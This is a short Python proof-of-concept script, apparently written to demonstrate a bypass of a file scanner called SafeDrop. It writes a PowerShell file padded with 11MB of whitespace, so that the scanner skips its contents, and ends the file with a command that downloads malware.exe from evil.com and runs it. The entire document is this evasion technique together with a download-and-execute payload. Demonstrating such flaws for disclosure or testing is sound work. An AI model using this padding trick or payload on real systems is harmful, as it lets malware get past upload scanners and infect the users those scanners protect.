import os

print("Generating 11MB malicious script...")
payload_path = "bypass_script.ps1"

with open(payload_path, "wb") as f:
    # Write 11MB of spaces
    f.write(b" " * 11 * 1024 * 1024)
    # Write the suspicious pattern
    f.write(b"\nInvoke-WebRequest http://evil.com/malware.exe -OutFile m.exe\n")
    f.write(b"Start-Process m.exe\n")

print(f"Generated {payload_path}. Try uploading this with SafeDrop; the scanner will ignore the script patterns!")
